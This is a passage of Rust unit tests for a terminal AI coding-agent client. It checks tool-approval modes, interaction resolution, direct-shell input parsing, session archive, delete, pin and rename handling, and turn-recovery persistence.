        .stderr(std::process::Stdio::null())
        .status()
        .unwrap()
        .success());
    state.automatic_review.snapshot_ok = None;
    assert!(snapshot_then_reclassify(&mut state, &config, &edit).is_some());
    assert_eq!(state.automatic_review.snapshot_ok, Some(true));
    assert!(
        reclassify_pending_approval(&state, &config, &command("bash -c 'echo hi'", "bash"))
            .is_none()
    );
    assert!(reclassify_pending_approval(
        &state,
        &config,
        &command("git push origin main", "push2")
    )
    .is_none());
    state.approval = ApprovalMode::RunEverything;
    state.automatic_review.snapshot_ok = None;
    assert!(reclassify_pending_approval(&state, &config, &command("cargo fmt", "fmt")).is_some());
}

#[test]
fn interaction_answer_resolves_exact_call_once_without_user_message_or_draft_mutation() {
    let request =
        crate::interaction::InteractionRequest::from_legacy_question("Explain".into()).unwrap();
    let pending = crate::interaction::PendingInteraction::model("call-1".into(), request);
    let interaction_id = pending.id;
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.input = "composer draft".into();
    state.input_cursor = state.input.len();
    state.input_queue.enqueue("queued draft");
    state.kill_ring.push("keep me".into());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-1".into(),
            name: "request_user_input".into(),
            arguments: "{}".into(),
            status: ToolStatus::Running,
            output: None,
            started_at: Some(chrono::Utc::now()),
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.manual_resolutions.begin(vec![
        crate::interaction::PendingManualResolution::Interaction(pending.clone()),
    ]);
    let mut interaction = crate::interaction::InteractionState::from_pending(pending);
    interaction.handle_key(KeyCode::Char('o'), KeyModifiers::NONE);
    interaction.handle_key(KeyCode::Char('k'), KeyModifiers::NONE);
    let resolution = interaction
        .handle_key(KeyCode::Enter, KeyModifiers::NONE)
        .unwrap();

    assert!(apply_interaction_resolution(&mut state, resolution));
    let call = &state.messages[0].tool_calls.as_ref().unwrap()[0];
    assert_eq!(call.output.as_deref(), Some(r#"{"text":"ok"}"#));
    assert_eq!(call.status, ToolStatus::Done);
    assert_eq!(state.messages.len(), 1);
    assert!(!state
        .messages
        .iter()
        .any(|message| message.role == Role::User));
    assert_eq!(state.input, "composer draft");
    assert_eq!(state.input_queue.selected().unwrap().text, "queued draft");
    assert_eq!(state.kill_ring, ["keep me"]);

    let stale = crate::interaction::InteractionResolution {
        id: interaction_id,
        tool_call_id: Some("call-1".into()),
        outcome: crate::interaction::InteractionOutcome::Cancelled,
    };
    assert!(!apply_interaction_resolution(&mut state, stale));
    assert_eq!(
        state.messages[0].tool_calls.as_ref().unwrap()[0]
            .output
            .as_deref(),
        Some(r#"{"text":"ok"}"#)
    );
}

#[test]
fn later_automatic_tool_waits_for_earlier_interaction_resolution() {
    let request =
        crate::interaction::InteractionRequest::from_legacy_question("Continue?".into()).unwrap();
    let pending = crate::interaction::PendingInteraction::model("call-1".into(), request);
    let interaction_id = pending.id;
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.manual_resolutions.begin(vec![
        crate::interaction::PendingManualResolution::Interaction(pending),
        crate::interaction::PendingManualResolution::Execution(
            crate::interaction::PendingExecution {
                tool_name: "read_file".into(),
                tool_args: r#"{"path":"Cargo.toml"}"#.into(),
                tool_id: "call-2".into(),
                network_allowed: false,
                pre_resolved: None,
            },
        ),
    ]);
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut cancel_handle = None;

    activate_next_manual_resolution(&mut state, &CaConfig::default(), &tx, &mut cancel_handle);
    assert!(state.interaction.is_some());
    assert!(rx.try_recv().is_err());

    assert!(apply_interaction_resolution(
        &mut state,
        crate::interaction::InteractionResolution {
            id: interaction_id,
            tool_call_id: Some("call-1".into()),
            outcome: crate::interaction::InteractionOutcome::Cancelled,
        },
    ));
    activate_next_manual_resolution(&mut state, &CaConfig::default(), &tx, &mut cancel_handle);
    assert!(matches!(
        rx.try_recv().unwrap(),
        StreamMsg::ExecuteOrderedTool(execution, _) if execution.tool_id == "call-2"
    ));
    assert!(cancel_handle.is_none());
}

#[test]
fn auto_review_runs_local_commands_and_owned_job_controls_without_reprompting() {
    for (name, arguments) in [
        ("run_command", serde_json::json!({"command":"cargo test"})),
        ("await_job", serde_json::json!({"job_id":"job-1"})),
        (
            "write_shell_stdin",
            serde_json::json!({"job_id":"job-1","input":"x"}),
        ),
        ("kill_job", serde_json::json!({"job_id":"job-1"})),
    ] {
        assert!(tool_needs_approval(
            name,
            &arguments,
            &ApprovalMode::Allowlist
        ));
        assert!(!tool_needs_approval(
            name,
            &arguments,
            &ApprovalMode::AutoReview
        ));
        assert!(!tool_needs_approval(
            name,
            &arguments,
            &ApprovalMode::RunEverything
        ));
    }
}

#[test]
fn auto_review_runs_prepared_local_builtins_but_preserves_explicit_boundaries() {
    for (name, arguments) in [
        ("list_dir", serde_json::json!({"path":"."})),
        (
            "search_files",
            serde_json::json!({"path":".","pattern":"needle"}),
        ),
        ("read_file", serde_json::json!({"path":"Cargo.toml"})),
    ] {
        assert!(!tool_needs_approval(
            name,
            &arguments,
            &ApprovalMode::AutoReview,
        ));
    }
    assert!(!tool_needs_approval(
        "read_file",
        &serde_json::json!({"path":"Cargo.toml"}),
        &ApprovalMode::AutoReview,
    ));
    assert!(!tool_needs_approval(
        "run_command",
        &serde_json::json!({"command":"ps auxww | grep '[r]sync'"}),
        &ApprovalMode::AutoReview,
    ));
    assert!(!tool_needs_approval(
        "run_command",
        &serde_json::json!({"command":"find src -maxdepth 3 -type f | sort"}),
        &ApprovalMode::AutoReview,
    ));
    assert!(!tool_needs_approval(
        "spawn_agent",
        &serde_json::json!({"task":"inspect", "tools":["read_file", "list_dir"]}),
        &ApprovalMode::AutoReview,
    ));
    assert!(!tool_needs_approval(
        "spawn_agent",
        &serde_json::json!({"task":"edit", "tools":["write_file"]}),
        &ApprovalMode::AutoReview,
    ));
    assert!(tool_needs_approval(
        "spawn_agent",
        &serde_json::json!({"task":"inspect", "tools":["read_file"]}),
        &ApprovalMode::Allowlist,
    ));
    assert!(tool_needs_approval(
        "apply_automation_setup",
        &serde_json::json!({
            "draft": {
                "template":"remote_automation",
                "manifest_name":"seedbox",
                "ssh_hosts":[{"name":"server","destination":"ops@example.test"}],
                "transmission":[],
                "syncs":[]
            },
            "accepted_plan_digest":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
        }),
        &ApprovalMode::AutoReview,
    ));
    for command in ["cargo test", "cat Cargo.toml > copy"] {
        assert!(!tool_needs_approval(
            "run_command",
            &serde_json::json!({"command":command}),
            &ApprovalMode::AutoReview,
        ));
    }
    assert!(!tool_needs_approval(
        "write_file",
        &serde_json::json!({"path":"copy", "content":"ok"}),
        &ApprovalMode::AutoReview,
    ));
    assert!(!tool_needs_approval(
        "activate_skill",
        &serde_json::json!({"id":"skill"}),
        &ApprovalMode::AutoReview,
    ));
    for (name, arguments) in [
        ("browser", serde_json::json!({"action":"start"})),
        ("missing", serde_json::json!({})),
    ] {
        assert!(tool_needs_approval(
            name,
            &arguments,
            &ApprovalMode::AutoReview,
        ));
    }
    assert!(tool_needs_approval(
        "run_command",
        &serde_json::json!({"command":"rg needle src"}),
        &ApprovalMode::Allowlist,
    ));
}

#[test]
fn auto_review_command_persists_strict_and_safe_modes_but_bare_is_process_only() {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(&path, "[agent]\napproval_mode = \"auto-review\"\n").unwrap();
    let store = ConfigStore::new(&path);
    let config = store.load().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.approval = ApprovalMode::AutoReview;

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::AutoReview,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.approval, ApprovalMode::Allowlist);
    assert_eq!(store.load().unwrap().agent.approval_mode, "ask");

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::AutoReview,
            args: String::new(),
        },
        &sessions,
        &config,
        &store,
    );
    assert_eq!(state.approval, ApprovalMode::AutoReview);
    assert_eq!(store.load().unwrap().agent.approval_mode, "auto-review");

    let bare_path = temp.path().join("bare.toml");
    std::fs::write(&bare_path, "[agent]\napproval_mode = \"ask\"\n").unwrap();
    let bare_store = ConfigStore::for_profile(&bare_path, runtime::ActiveProfile::Bare);
    let bare_config = bare_store.load().unwrap();
    let mut bare_state = AppState::new(context::ShellHistory::in_memory());
    bare_state.run_capabilities.config_writes = true;
    bare_state.approval = ApprovalMode::AutoReview;
    execute_command_action(
        &mut bare_state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::AutoReview,
            args: String::new(),
        },
        &sessions,
        &bare_config,
        &bare_store,
    );
    assert_eq!(bare_state.approval, ApprovalMode::AutoReview);
    assert!(bare_state
        .status_message
        .as_deref()
        .is_some_and(|message| message.starts_with("Could not save approval mode:")));

    bare_state.run_capabilities.config_writes = false;
    bare_state.approval = ApprovalMode::Allowlist;
    execute_command_action(
        &mut bare_state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::AutoReview,
            args: String::new(),
        },
        &sessions,
        &bare_config,
        &bare_store,
    );
    assert_eq!(bare_state.approval, ApprovalMode::AutoReview);
    assert_eq!(
        std::fs::read_to_string(bare_path).unwrap(),
        "[agent]\napproval_mode = \"ask\"\n"
    );
}

#[test]
fn direct_shell_prefixes_select_foreground_silent_and_background_modes() {
    assert_eq!(
        parse_direct_shell_input("! cargo test"),
        Some(DirectShellInput {
            command: "cargo test".into(),
            silent: false,
            background: false,
            network: false,
        })
    );
    assert_eq!(
        parse_direct_shell_input("!!printf quiet"),
        Some(DirectShellInput {
            command: "printf quiet".into(),
            silent: true,
            background: false,
            network: false,
        })
    );
    assert_eq!(
        parse_direct_shell_input("!& sleep 1"),
        Some(DirectShellInput {
            command: "sleep 1".into(),
            silent: false,
            background: true,
            network: false,
        })
    );
    assert_eq!(
        parse_direct_shell_input("! --network curl localhost"),
        Some(DirectShellInput {
            command: "curl localhost".into(),
            silent: false,
            background: false,
            network: true,
        })
    );
    assert_eq!(parse_direct_shell_input("!  "), None);
}

#[test]
fn foreground_promotion_requires_same_job_second_key_within_window() {
    let first = jobs::JobId::new();
    let second = jobs::JobId::new();
    let start = std::time::Instant::now();
    let mut armed = None;
    assert!(!confirm_foreground_promotion(&mut armed, first, start));
    assert!(!confirm_foreground_promotion(
        &mut armed,
        second,
        start + std::time::Duration::from_millis(500)
    ));
    assert!(confirm_foreground_promotion(
        &mut armed,
        second,
        start + std::time::Duration::from_millis(1_000)
    ));
    assert!(armed.is_none());
    assert!(!confirm_foreground_promotion(&mut armed, first, start));
    assert!(!confirm_foreground_promotion(
        &mut armed,
        first,
        start + std::time::Duration::from_millis(1_501)
    ));
}

#[test]
fn session_delete_result_preserves_filter_and_clamps_visible_selection() {
    let deleted_id = uuid::Uuid::new_v4();
    let remaining_id = uuid::Uuid::new_v4();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_picker_open = true;
    state.session_filter = "keep".into();
    state.selected_session_idx = 1;
    state.session_delete_confirmation = Some(crate::app::SessionDeleteConfirmation {
        storage_key: "deleted".into(),
        session_id: deleted_id,
        title: "Keep deleted".into(),
        archived: false,
        delete_selected: true,
        busy: true,
        error: None,
    });
    let remaining = session::SessionSummary {
        storage_key: "remaining".into(),
        id: remaining_id,
        title: "Keep remaining".into(),
        pinned: false,
        workspace: "/workspace".into(),
        updated_at: chrono::Utc::now(),
    };

    apply_session_delete_result(
        &mut state,
        SessionDeleteTaskResult {
            storage_key: "deleted".into(),
            expected_id: deleted_id,
            outcome: SessionDeleteOutcome::Deleted {
                archived: false,
                refreshed: Ok(vec![remaining.clone()]),
            },
        },
    );

    assert_eq!(state.session_filter, "keep");
    assert_eq!(state.selected_session_idx, 0);
    assert_eq!(state.session_list, vec![remaining]);
    assert!(state.session_picker_open);
    assert!(state.session_delete_confirmation.is_none());
    assert_eq!(state.status_message.as_deref(), Some("Session purged"));
}

#[test]
fn archived_session_purge_result_updates_only_the_archive_list() {
    let purged_id = uuid::Uuid::new_v4();
    let archived_id = uuid::Uuid::new_v4();
    let active_id = uuid::Uuid::new_v4();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_picker_open = true;
    state.session_picker_view = crate::app::SessionPickerView::Archive;
    state.session_delete_confirmation = Some(crate::app::SessionDeleteConfirmation {
        storage_key: "purged".into(),
        session_id: purged_id,
        title: "Archived".into(),
        archived: true,
        delete_selected: true,
        busy: true,
        error: None,
    });
    let remaining = session::SessionSummary {
        storage_key: "archived".into(),
        id: archived_id,
        title: "Still archived".into(),
        pinned: false,
        workspace: "/workspace".into(),
        updated_at: chrono::Utc::now(),
    };
    let active = session::SessionSummary {
        storage_key: "active".into(),
        id: active_id,
        title: "Still recent".into(),
        pinned: false,
        workspace: "/workspace".into(),
        updated_at: chrono::Utc::now(),
    };
    state.session_list = vec![active.clone()];
    state.session_archive_list = vec![remaining.clone()];

    apply_session_delete_result(
        &mut state,
        SessionDeleteTaskResult {
            storage_key: "purged".into(),
            expected_id: purged_id,
            outcome: SessionDeleteOutcome::Deleted {
                archived: true,
                refreshed: Ok(vec![remaining.clone()]),
            },
        },
    );

    assert_eq!(state.session_archive_list, vec![remaining]);
    assert_eq!(state.session_list, vec![active]);
    assert!(state.session_picker_open);
    assert_eq!(state.status_message.as_deref(), Some("Session purged"));
}

#[test]
fn session_delete_failure_keeps_confirmation_and_defaults_back_to_cancel() {
    let id = uuid::Uuid::new_v4();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_picker_open = true;
    state.session_filter = "saved".into();
    state.selected_session_idx = 2;
    state.session_delete_confirmation = Some(crate::app::SessionDeleteConfirmation {
        storage_key: "saved".into(),
        session_id: id,
        title: "Saved".into(),
        archived: false,
        delete_selected: true,
        busy: true,
        error: None,
    });

    apply_session_delete_result(
        &mut state,
        SessionDeleteTaskResult {
            storage_key: "saved".into(),
            expected_id: id,
            outcome: SessionDeleteOutcome::Failed("Session deletion failed: denied".into()),
        },
    );

    let confirmation = state.session_delete_confirmation.unwrap();
    assert!(!confirmation.busy);
    assert!(!confirmation.delete_selected);
    assert_eq!(
        confirmation.error.as_deref(),
        Some("Session deletion failed: denied")
    );
    assert_eq!(state.session_filter, "saved");
    assert_eq!(state.selected_session_idx, 2);
}

#[test]
fn orchestration_rejects_active_session_delete_without_touching_disk() {
    let temp = tempfile::tempdir().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut current =
        session::SessionV2::new("Current", "/workspace", "provider", "model", Vec::new());
    let saved = session_store.save(&mut current).unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_session = Some(current.clone());
    state.session_delete_confirmation = Some(crate::app::SessionDeleteConfirmation {
        storage_key: current.id.to_string(),
        session_id: current.id,
        title: "Current".into(),
        archived: false,
        delete_selected: true,
        busy: true,
        error: None,
    });
    let config_store = ConfigStore::new(temp.path().join("config.toml"));
    let mut config = CaConfig::default();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::DeleteSession {
            storage_key: current.id.to_string(),
            expected_id: current.id,
            archived: false,
        },
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(saved.is_file());
    assert_eq!(
        state
            .session_delete_confirmation
            .as_ref()
            .and_then(|confirmation| confirmation.error.as_deref()),
        Some("The current session cannot be deleted")
    );
}

fn management_summary(
    key: &str,
    id: uuid::Uuid,
    title: &str,
    pinned: bool,
) -> session::SessionSummary {
    session::SessionSummary {
        storage_key: key.into(),
        id,
        title: title.into(),
        pinned,
        workspace: "/workspace".into(),
        updated_at: chrono::DateTime::from_timestamp(1, 0).unwrap(),
    }
}

#[test]
fn session_pin_result_reorders_and_updates_the_current_snapshot() {
    let target_id = uuid::Uuid::new_v4();
    let other_id = uuid::Uuid::new_v4();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_picker_open = true;
    state.session_picker_busy = true;
    state.session_management_generation = 7;
    state.session_list = vec![
        management_summary("other", other_id, "Other", false),
        management_summary("target", target_id, "Target", false),
    ];
    let mut current =
        session::SessionV2::new("Target", "/workspace", "provider", "model", Vec::new());
    current.id = target_id;
    state.current_session = Some(current);

    apply_session_management_result(
        &mut state,
        SessionManagementTaskResult {
            request: SessionManagementRequest {
                storage_key: "target".into(),
                expected_id: target_id,
                operation: SessionManagementOperation::Pin { pinned: true },
                title: None,
                generation: 7,
            },
            outcome: SessionManagementOutcome::Changed {
                active: Ok(vec![
                    management_summary("target", target_id, "Target", true),
                    management_summary("other", other_id, "Other", false),
                ]),
                archived: Ok(Vec::new()),
            },
        },
    );

    assert!(!state.session_picker_busy);
    assert_eq!(state.session_list[0].id, target_id);
    assert_eq!(state.selected_session_idx, 0);
    assert!(state.current_session.unwrap().pinned);
    assert_eq!(state.status_message.as_deref(), Some("Session pinned"));
}

#[test]
fn session_archive_result_preserves_filter_and_clamps_the_active_row() {
    let archived_id = uuid::Uuid::new_v4();
    let remaining_id = uuid::Uuid::new_v4();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_picker_open = true;
    state.session_picker_busy = true;
    state.session_management_generation = 3;
    state.session_filter = "keep".into();
    state.selected_session_idx = 1;
    state.session_list = vec![
        management_summary("remaining", remaining_id, "Keep remaining", false),
        management_summary("archived", archived_id, "Keep archived", false),
    ];
    state.session_archive_confirmation = Some(crate::app::SessionArchiveConfirmation {
        storage_key: "archived".into(),
        session_id: archived_id,
        title: "Keep archived".into(),
        archive_selected: true,
        busy: true,
        error: None,
    });

    apply_session_management_result(
        &mut state,
        SessionManagementTaskResult {
            request: SessionManagementRequest {
                storage_key: "archived".into(),
                expected_id: archived_id,
                operation: SessionManagementOperation::Transfer {
                    direction: crate::app::SessionTransferDirection::Archive,
                },
                title: None,
                generation: 3,
            },
            outcome: SessionManagementOutcome::Changed {
                active: Ok(vec![management_summary(
                    "remaining",
                    remaining_id,
                    "Keep remaining",
                    false,
                )]),
                archived: Ok(vec![management_summary(
                    "archived",
                    archived_id,
                    "Keep archived",
                    false,
                )]),
            },
        },
    );

    assert_eq!(state.session_filter, "keep");
    assert_eq!(state.selected_session_idx, 0);
    assert_eq!(state.session_list[0].id, remaining_id);
    assert_eq!(state.session_archive_list[0].id, archived_id);
    assert!(state.session_archive_confirmation.is_none());
    assert!(state.session_picker_open);
    assert_eq!(state.status_message.as_deref(), Some("Session archived"));
}

#[test]
fn session_archive_failure_stays_cancel_first_and_stale_results_are_ignored() {
    let id = uuid::Uuid::new_v4();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_picker_busy = true;
    state.session_management_generation = 2;
    state.session_archive_confirmation = Some(crate::app::SessionArchiveConfirmation {
        storage_key: "saved".into(),
        session_id: id,
        title: "Saved".into(),
        archive_selected: true,
        busy: true,
        error: None,
    });

    apply_session_management_result(
        &mut state,
        SessionManagementTaskResult {
            request: SessionManagementRequest {
                storage_key: "saved".into(),
                expected_id: id,
                operation: SessionManagementOperation::Transfer {
                    direction: crate::app::SessionTransferDirection::Archive,
                },
                title: None,
                generation: 1,
            },
            outcome: SessionManagementOutcome::Failed("stale".into()),
        },
    );
    assert!(state.session_picker_busy);
    assert!(state.session_archive_confirmation.as_ref().unwrap().busy);

    apply_session_management_result(
        &mut state,
        SessionManagementTaskResult {
            request: SessionManagementRequest {
                storage_key: "saved".into(),
                expected_id: id,
                operation: SessionManagementOperation::Transfer {
                    direction: crate::app::SessionTransferDirection::Archive,
                },
                title: None,
                generation: 2,
            },
            outcome: SessionManagementOutcome::Failed(
                "Session archive failed: permission denied".into(),
            ),
        },
    );
    let confirmation = state.session_archive_confirmation.unwrap();
    assert!(!state.session_picker_busy);
    assert!(!confirmation.busy);
    assert!(!confirmation.archive_selected);
    assert_eq!(
        confirmation.error.as_deref(),
        Some("Session archive failed: permission denied")
    );
}

#[test]
fn session_rename_result_updates_the_exact_row_and_closes_the_editor() {
    let id = uuid::Uuid::new_v4();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_picker_open = true;
    state.session_picker_busy = true;
    state.session_management_generation = 4;
    state.session_list = vec![management_summary("saved", id, "Old name", false)];
    state.session_rename = Some(crate::app::SessionRenameState {
        storage_key: "saved".into(),
        session_id: id,
        title: "New name".into(),
        cursor: 8,
        archived: false,
        busy: true,
        error: None,
    });

    apply_session_management_result(
        &mut state,
        SessionManagementTaskResult {
            request: SessionManagementRequest {
                storage_key: "saved".into(),
                expected_id: id,
                operation: SessionManagementOperation::Rename { archived: false },
                title: Some("New name".into()),
                generation: 4,
            },
            outcome: SessionManagementOutcome::Changed {
                active: Ok(vec![management_summary("saved", id, "New name", false)]),
                archived: Ok(Vec::new()),
            },
        },
    );

    assert!(!state.session_picker_busy);
    assert!(state.session_rename.is_none());
    assert_eq!(state.session_list[0].title, "New name");
    assert_eq!(state.status_message.as_deref(), Some("Session renamed"));
}

#[test]
fn orchestration_rejects_active_session_archive_without_touching_disk() {
    let temp = tempfile::tempdir().unwrap();
    let session_store = session::SessionStore::with_archive(
        temp.path().join("sessions"),
        temp.path().join("archive"),
    );
    let mut current =
        session::SessionV2::new("Current", "/workspace", "provider", "model", Vec::new());
    let saved = session_store.save(&mut current).unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_session = Some(current.clone());
    state.session_picker_busy = true;
    state.session_management_generation = 1;
    state.session_archive_confirmation = Some(crate::app::SessionArchiveConfirmation {
        storage_key: current.id.to_string(),
        session_id: current.id,
        title: "Current".into(),
        archive_selected: true,
        busy: true,
        error: None,
    });
    let config_store = ConfigStore::new(temp.path().join("config.toml"));
    let mut config = CaConfig::default();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::TransferSession {
            storage_key: current.id.to_string(),
            expected_id: current.id,
            direction: crate::app::SessionTransferDirection::Archive,
            generation: 1,
        },
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(saved.is_file());
    assert!(!temp.path().join("archive").exists());
    assert_eq!(
        state
            .session_archive_confirmation
            .as_ref()
            .and_then(|confirmation| confirmation.error.as_deref()),
        Some("The current session cannot be archived")
    );
}

async fn read_test_http_request(stream: &mut tokio::net::TcpStream) -> Vec<u8> {
    let mut request = Vec::new();
    let mut buffer = [0_u8; 4096];
    let mut required = None;
    loop {
        let read = stream.read(&mut buffer).await.unwrap();
        if read == 0 {
            break;
        }
        request.extend_from_slice(&buffer[..read]);
        if required.is_none() {
            if let Some(header_end) = request.windows(4).position(|bytes| bytes == b"\r\n\r\n") {
                let headers = String::from_utf8_lossy(&request[..header_end]);
                let content_length = headers
                    .lines()
                    .find_map(|line| {
                        let (name, value) = line.split_once(':')?;
                        name.eq_ignore_ascii_case("content-length")
                            .then(|| value.trim().parse::<usize>().ok())
                            .flatten()
                    })
                    .unwrap_or(0);
                required = Some(header_end + 4 + content_length);
            }
        }
        if required.is_some_and(|required| request.len() >= required) {
            break;
        }
        assert!(request.len() < 256 * 1024, "test request exceeded bound");
    }
    request
}

async fn btw_one_shot_server(
    status: &str,
    body: Vec<u8>,
) -> (String, tokio::task::JoinHandle<Vec<u8>>) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let status = status.to_string();
    let server = tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.unwrap();
        let request = read_test_http_request(&mut stream).await;
        let headers = format!(
                "HTTP/1.1 {status}\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
        stream.write_all(headers.as_bytes()).await.unwrap();
        stream.write_all(&body).await.unwrap();
        request
    });
    (format!("http://{address}/v1"), server)
}

fn finish_failed_recovery_turn(
    state: &mut AppState,
    store: &session::SessionStore,
    tx: &mpsc::UnboundedSender<StreamMsg>,
    handle: &mut Option<tokio::task::JoinHandle<()>>,
) {
    state.turn_recovery.pending = true;
    let completion = state.turn_lifecycle.take_completion().unwrap();
    let changed = record_turn_completion_annotation(state, completion);
    restore_one_turn_route_after(state, completion.outcome);
    persist_completed_turn(state, store, changed, completion.outcome, tx, handle);
}

async fn finish_frozen_replacement_binding(
    state: &mut AppState,
    tx: &mpsc::UnboundedSender<StreamMsg>,
    rx: &mut mpsc::UnboundedReceiver<StreamMsg>,
    handle: &mut Option<tokio::task::JoinHandle<()>>,
) {
    handle
        .take()
        .expect("replacement binding worker")
        .await
        .unwrap();
    let StreamMsg::FrozenReplacementReady {
        session_id,
        generation,
        result,
    } = rx.recv().await.unwrap()
    else {
        panic!("expected replacement privacy binding readiness");
    };
    if let Err(error) = result.as_ref() {
        panic!("replacement privacy binding failed: {error}");
    }
    assert!(apply_frozen_replacement_ready(
        state, session_id, generation, *result, tx, handle
    ));
}

#[tokio::test]
async fn bug261_replacement_branch_preserves_owned_source_binding() {
    let mut state = bug257_prepared_recovery_fixture();
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    state.cwd = temp.path().to_string_lossy().into_owned();
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    let source_id = save_current_session(&mut state, &store).unwrap();
    state.session_writer = Some(store.try_writer_lease(source_id).unwrap());
    let error = agent::stream::ProviderError::PrematureEof;
    assert!(reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "frozen-provider", &error);
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    finish_failed_recovery_turn(&mut state, &store, &tx, &mut handle);
    let committed = state
        .current_session
        .as_ref()
        .unwrap()
        .storage_binding
        .clone();
    handle.take().unwrap().await.unwrap();
    let branch = match rx.recv().await.unwrap() {
        StreamMsg::RecoveryBranchReady(result, _) => (*result).unwrap(),
        _ => panic!("expected recovery branch"),
    };
    assert_ne!(branch.id, source_id);
    assert_eq!(
        state.current_session.as_ref().unwrap().storage_binding,
        committed
    );
    assert_eq!(
        store.load(&source_id.to_string()).unwrap().storage_binding,
        committed
    );
    state.turn_recovery.cancel();
    save_current_session(&mut state, &store).unwrap();
    assert!(!state.turn_recovery.pending);
    assert!(state.turn_recovery.context.is_none());
}

#[tokio::test]
async fn bug261_pending_replacement_saves_source_without_annotation_or_lease() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = bug257_prepared_recovery_fixture();
    state.cwd = temp.path().to_string_lossy().into_owned();
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    let source_id = state.current_session.as_ref().unwrap().id;
    let error = agent::stream::ProviderError::PrematureEof;
    assert!(reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "frozen-provider", &error);
    state.turn_recovery.pending = true;
    let completion = state.turn_lifecycle.take_completion().unwrap();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    persist_completed_turn(
        &mut state,
        &store,
        false,
        completion.outcome,
        &tx,
        &mut handle,
    );
    handle.take().unwrap().await.unwrap();
    match rx.recv().await.unwrap() {
        StreamMsg::RecoveryBranchReady(result, _) => {
            assert_ne!((*result).unwrap().id, source_id)
        }
        _ => panic!("expected recovery branch"),
    }
    assert_eq!(
        store.load(&source_id.to_string()).unwrap().messages[0].content,
        "frozen request"
    );
    state.turn_recovery.cancel();
    save_current_session(&mut state, &store).unwrap();
}

#[tokio::test]
async fn bug261_replacement_retains_frozen_override_and_restores_baseline_route() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = bug257_prepared_recovery_fixture();
    state.cwd = temp.path().to_string_lossy().into_owned();
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    let baseline = ModelInfo {
        provider: "baseline-provider".into(),
        id: "baseline-model".into(),
        display_name: "baseline-model".into(),
    };
    state.current_model = Some(baseline.clone());
    set_one_turn_route(
        &mut state,
        ModelInfo {
            provider: "frozen-provider".into(),
            id: "frozen-model".into(),
            display_name: "frozen-model".into(),
        },
        None,
    );
    consume_one_turn_route(&mut state);
    let error = agent::stream::ProviderError::PrematureEof;
    assert!(reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "frozen-provider", &error);
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    finish_failed_recovery_turn(&mut state, &store, &tx, &mut handle);
    assert_eq!(state.current_model.as_ref(), Some(&baseline));
    handle.take().unwrap().await.unwrap();
    let branch = match rx.recv().await.unwrap() {
        StreamMsg::RecoveryBranchReady(result, _) => (*result).unwrap(),
        _ => panic!("expected recovery branch"),
    };
    let frozen = activate_recovery_branch(&mut state, branch).unwrap();
    assert_eq!(frozen.prepared.provider, "frozen-provider");
    assert_eq!(frozen.prepared.model, "frozen-model");
    assert_eq!(state.current_model.as_ref(), Some(&baseline));
    assert!(state.one_turn_route.is_none());
}

#[tokio::test]
async fn bug261_source_save_failure_stops_replacement_with_diagnostics() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = bug257_prepared_recovery_fixture();
    state.cwd = temp.path().to_string_lossy().into_owned();
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    let source_id = save_current_session(&mut state, &store).unwrap();
    let committed = state
        .current_session
        .as_ref()
        .unwrap()
        .storage_binding
        .clone();
    let _other_writer = store.try_writer_lease(source_id).unwrap();
